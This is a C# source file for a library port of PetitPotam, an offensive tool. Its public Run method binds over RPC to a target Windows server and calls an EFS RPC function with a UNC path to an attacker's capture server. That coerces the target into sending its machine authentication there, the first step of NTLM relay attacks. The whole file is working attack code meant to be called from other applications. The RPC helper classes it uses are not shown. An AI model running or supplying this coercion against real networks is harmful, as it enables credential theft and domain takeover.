// PetitPotam C# - EFS RPC coercion library
// Port of the original C++ PetitPotam by topotam (@topotam77)

using System;

namespace PetitPotam.CSharp
{
    /// <summary>
    /// Public entry point for running the PetitPotam EFS RPC coercion from another application.
    /// </summary>
    public static class PetitPotamClient
    {
        private const int ERROR_BAD_NETPATH = 53;
        private const int ERROR_ACCESS_DENIED = 5;

        /// <summary>
        /// Runs the PetitPotam coercion: binds to the target, invokes the specified EFS RPC with a UNC path
        /// pointing at the capture server, and interprets the result.
        /// </summary>
        /// <param name="captureServerIp">IP or hostname of the server that will capture the authentication (UNC path points here).</param>
        /// <param name="targetServerIp">IP or hostname of the target server to coerce.</param>
        /// <param name="api">Which EFS RPC to use (1-7).</param>
        /// <returns>A result indicating success or failure and the error code returned.</returns>
        public static PetitPotamResult Run(string captureServerIp, string targetServerIp, EfsApi api)
        {
            if (string.IsNullOrEmpty(captureServerIp))
                return PetitPotamResult.Fail(-1, "captureServerIp is null or empty.");
            if (string.IsNullOrEmpty(targetServerIp))
                return PetitPotamResult.Fail(-1, "targetServerIp is null or empty.");

            string uncPath = string.Format("\\\\{0}\\test\\topotam.exe", captureServerIp);
            int apiNumber = (int)api;

            IntPtr binding = IntPtr.Zero;
            try
            {
                binding = RpcBinding.Bind(targetServerIp);
                if (binding == IntPtr.Zero)
                    return PetitPotamResult.Fail(-1, "Failed to bind to target.");

                int hr = EfsRpcClient.Invoke(binding, uncPath, apiNumber);

                if (hr == -1)
                    return PetitPotamResult.Fail(-1, "Did not receive expected output. Attack might have failed.");

                // Success for coercion: target tries to reach UNC and fails with expected errors
                int errorGroup = (apiNumber == 7) ? 2 : 1;
                if (errorGroup == 1 && hr == ERROR_BAD_NETPATH)
                    return PetitPotamResult.Ok();
                if (errorGroup == 2 && hr == ERROR_ACCESS_DENIED)
                    return PetitPotamResult.Ok();

                return PetitPotamResult.Fail(hr, "Did not receive expected output. Attack might have failed.");
            }
            finally
            {
                RpcBinding.Free(ref binding);
            }
        }
    }
}
